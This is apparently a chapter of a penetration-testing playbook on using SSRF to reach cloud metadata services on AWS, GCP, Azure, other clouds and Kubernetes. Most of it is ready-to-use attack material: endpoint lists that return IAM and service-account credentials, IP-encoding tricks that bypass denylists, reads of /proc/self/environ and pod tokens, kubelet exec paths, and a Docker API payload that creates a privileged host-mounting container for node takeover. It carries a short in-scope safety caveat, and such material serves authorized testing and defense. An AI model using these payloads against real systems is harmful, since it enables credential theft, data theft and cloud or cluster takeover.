# Cloud Metadata Exploitation

The highest-value SSRF target on cloud-hosted apps: the **instance metadata service**
(`169.254.169.254` and friends), which hands out short-lived IAM/identity credentials to
anything that can make a local HTTP request. SSRF → metadata → cloud credentials →
frequently **account takeover** (the Capital One pattern:
[Krebs](https://krebsonsecurity.com/2019/08/what-we-can-learn-from-the-capital-one-hack/)).

Always hit the plain IP first (`http://169.254.169.254/`), then the per-cloud specifics
below. If a header is required (GCP/Azure), you need a sink that sets headers or a
redirect that preserves them — note which sinks allow that (webhooks, "custom HTTP
request", many request-smuggling chains).

> **Safety:** demonstrate reach with a non-sensitive field (`ami-id`, instance region, a
> redacted role name) and state that credentials *are* retrievable. Don't exfiltrate or
> use live production credentials beyond what proves the finding in-scope.

---

## AWS EC2 — IMDS

### IMDSv1 (request/response, no token) — GET only
Works wherever IMDSv1 is still enabled (very common). Pure GET SSRF suffices.
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/           → role name
http://169.254.169.254/latest/meta-data/iam/security-credentials/‹ROLE›      → AccessKeyId / SecretAccessKey / Token  ★
http://169.254.169.254/latest/dynamic/instance-identity/document             → account id, region, instance id
http://169.254.169.254/latest/user-data                                      → bootstrap scripts (often has secrets) ★
http://169.254.169.254/latest/meta-data/iam/info
```
Encoded forms of the IP for denylist bypass: `http://2852039166/…`,
`http://0xA9FEA9FE/…`, `http://[::ffff:a9fe:a9fe]/…` (`03` §A).

### IMDSv2 (session-oriented, token required)
AWS's SSRF hardening. Two steps:
```
# 1) get a token — must be PUT with a TTL header:
PUT http://169.254.169.254/latest/api/token
     X-aws-ec2-metadata-token-ttl-seconds: 21600
# 2) use it on every GET:
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/‹ROLE›
     X-aws-ec2-metadata-token: ‹TOKEN›
```
**When you can still do it via SSRF:**
- The sink lets you set **method + headers** (webhook/"send custom HTTP request"/API-
  client features) → do both calls directly. ★
- You can chain a **307/308 redirect** that preserves the `PUT` method + body (`03` §C3).
- ⚑ IMDSv2 also enforces a **hop limit** (default 1 when set, 2 default) and rejects
  `X-Forwarded-For` — a reverse-proxy SSRF one hop too far will fail even with a token.
  Metadata options can require tokens (`HttpTokens=required`) which fully disables v1.

### ECS / EKS / Fargate task roles
Containers get creds from a **relative URI** on `169.254.170.2`, injected via env:
```
http://169.254.170.2/v2/credentials/‹UUID›
http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI}
http://169.254.170.2${AWS_CONTAINER_CREDENTIALS_FULL_URI}
# read the env first if you have file:// :  file:///proc/self/environ
```

### Lambda
No `169.254.*` IMDS; credentials live in **environment variables**. Use `file://` or an
in-process read:
```
file:///proc/self/environ      → AWS_ACCESS_KEY_ID / AWS_SECRET_ACCESS_KEY / AWS_SESSION_TOKEN / _HANDLER
# Lambda Runtime API (from inside the function only): http://127.0.0.1:9001/2018-06-01/runtime/...
```

**Impact:** assume the role with the stolen keys (`aws sts get-caller-identity`), then
S3/Secrets Manager/KMS/DynamoDB per the role's policy → data theft, lateral movement,
sometimes admin. `user-data`/env secrets often hold DB passwords and API keys directly.

---

## Google Cloud (GCE / GKE / Cloud Run / Cloud Functions)

Requires a header — `Metadata-Flavor: Google` (or legacy `X-Google-Metadata-Request:
True`). Query-only SSRF without header control won't work; use a header-capable sink.
```
http://metadata.google.internal/computeMetadata/v1/            (Metadata-Flavor: Google)
http://169.254.169.254/computeMetadata/v1/                     (same, by IP)
# service-account OAuth token — the prize:
.../computeMetadata/v1/instance/service-accounts/default/token          ★ → access_token
.../computeMetadata/v1/instance/service-accounts/default/email
.../computeMetadata/v1/instance/service-accounts/default/scopes
# identity token (useful against IAP / other GCP services):
.../computeMetadata/v1/instance/service-accounts/default/identity?audience=‹aud›
# full recursive dump (grab everything, incl. ssh-keys, attributes):
.../computeMetadata/v1/?recursive=true&alt=json                ★
.../computeMetadata/v1/project/attributes/
.../computeMetadata/v1/instance/attributes/kube-env            (GKE: node bootstrap creds)
```
⚑ GCP requires the `Metadata-Flavor` header specifically to *prevent* trivial SSRF; the
legacy `?recursive` with header is the quickest full-dump. GKE `kube-env` can yield
cluster bootstrap credentials.

**Impact:** the SA `access_token` → call Google APIs as the service account (GCS, compute,
secretmanager). Recursive dump often leaks SSH keys and project metadata.

---

## Azure (VMs / App Service / AKS)

IMDS needs `Metadata: true` and an `api-version`.
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01           (Metadata: true)  ★
http://169.254.169.254/metadata/instance/compute?api-version=2021-02-01&format=json
# managed-identity OAuth token — the prize:
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/   ★
#   resource= also: https://vault.azure.net, https://storage.azure.com/, https://graph.microsoft.com/
```
**App Service / Functions** expose the token endpoint via env instead of IMDS:
```
# env vars IDENTITY_ENDPOINT + IDENTITY_HEADER:
GET ${IDENTITY_ENDPOINT}?resource=https://management.azure.com/&api-version=2019-08-01
     X-IDENTITY-HEADER: ${IDENTITY_HEADER}
```
**Impact:** the managed-identity token → ARM/Key Vault/Storage as that identity. Key Vault
token (`resource=https://vault.azure.net`) often unlocks app secrets directly.

---

## Other providers

| Cloud | Endpoint | Header? | Yields |
|---|---|---|---|
| **DigitalOcean** | `http://169.254.169.254/metadata/v1.json` (and `/metadata/v1/…`) | none | user-data, SSH keys, tags, region, droplet id |
| **Alibaba Cloud** | `http://100.100.100.200/latest/meta-data/` | none | RAM role creds at `…/ram/security-credentials/‹role›`, user-data |
| **Oracle Cloud (OCI)** | `http://192.0.0.192/opc/v1/instance/` and `…/opc/v2/…` | v2 wants `Authorization: Bearer Oracle` | instance metadata, `…/identity/` dynamic-group creds |
| **OpenStack** | `http://169.254.169.254/openstack/latest/meta_data.json` | none | user-data, keys |
| **Hetzner** | `http://169.254.169.254/hetzner/v1/metadata` | none | instance data |
| **Tencent** | `http://metadata.tencentyun.com/latest/meta-data/` | none | CAM role creds |
| **IBM Cloud** | `http://169.254.169.254/metadata/v1/` | token flow (PUT) | IAM token |

---

## Kubernetes & container runtimes

If the SSRF fires **inside a pod/node**, the cluster control plane and node agents are
local-network reachable — often more dangerous than the cloud IMDS.

- **In-pod service-account token (file read, not HTTP):**
  ```
  file:///var/run/secrets/kubernetes.io/serviceaccount/token      → bearer JWT  ★
  file:///var/run/secrets/kubernetes.io/serviceaccount/namespace
  file:///var/run/secrets/kubernetes.io/serviceaccount/ca.crt
  ```
- **API server** (use the token above, or anonymous if misconfigured):
  ```
  https://kubernetes.default.svc/   https://10.0.0.1:443/   https://‹apiserver›:6443/
  https://kubernetes.default.svc/api/v1/namespaces/‹ns›/secrets      (with Authorization: Bearer ‹token›)  ★
  ```
- **Kubelet (read-only :10255, full :10250):** list and exec into pods.
  ```
  http://‹node-ip›:10255/pods            (read-only, often unauth)
  https://‹node-ip›:10250/pods           (full API)
  https://‹node-ip›:10250/run/‹ns›/‹pod›/‹container›  → command exec  ★ (if unauth/misconfigured)
  https://‹node-ip›:10250/exec/…  /  /logs/…
  ```
- **etcd (:2379):** full cluster state/secrets if reachable and unauth.
  ```
  http://‹node›:2379/v2/keys/?recursive=true
  ```
- **Docker socket / API (:2375 TCP, or the unix socket via gopher):** container → host.
  ```
  http://127.0.0.1:2375/version   http://127.0.0.1:2375/containers/json
  # create a privileged container mounting the host fs → RCE on the node:
  POST /containers/create {"Image":"alpine","Cmd":["/bin/sh"],"HostConfig":{"Binds":["/:/host"],"Privileged":true}}
  # over a unix socket, smuggle the HTTP request with gopher (`06`).
  ```
- **Cloud node creds via SSRF-in-pod:** GKE `kube-env` (above), EKS node IMDS role
  (`169.254.169.254` with the node's instance profile — often broader than the pod's).

**Impact ladder here:** SA token → read secrets in-namespace → (RBAC permitting) create
pods / exec → kubelet exec → **node RCE** → Docker socket / host mount → **cluster
takeover**. Report the exact token's RBAC (`kubectl auth can-i --list` equivalent) to
scope severity.

---

## Quick metadata triage

1. `http://169.254.169.254/` returns/times-out differently from a dead IP → you have
   metadata reach.
2. No header control? AWS IMDSv1, DO, Alibaba, Oracle(v1), OpenStack still work GET-only.
3. Header control (webhook/custom-HTTP sink) or 307-redirect? Unlock GCP, Azure, AWS
   IMDSv2.
4. `file://` available? Grab `/proc/self/environ` (Lambda/ECS creds, k8s token path).
5. Inside k8s? Read the SA token file, then hit `kubernetes.default.svc` and kubelet.
6. Pull the **least-sensitive proof**, note what's retrievable, and escalate per `08`.
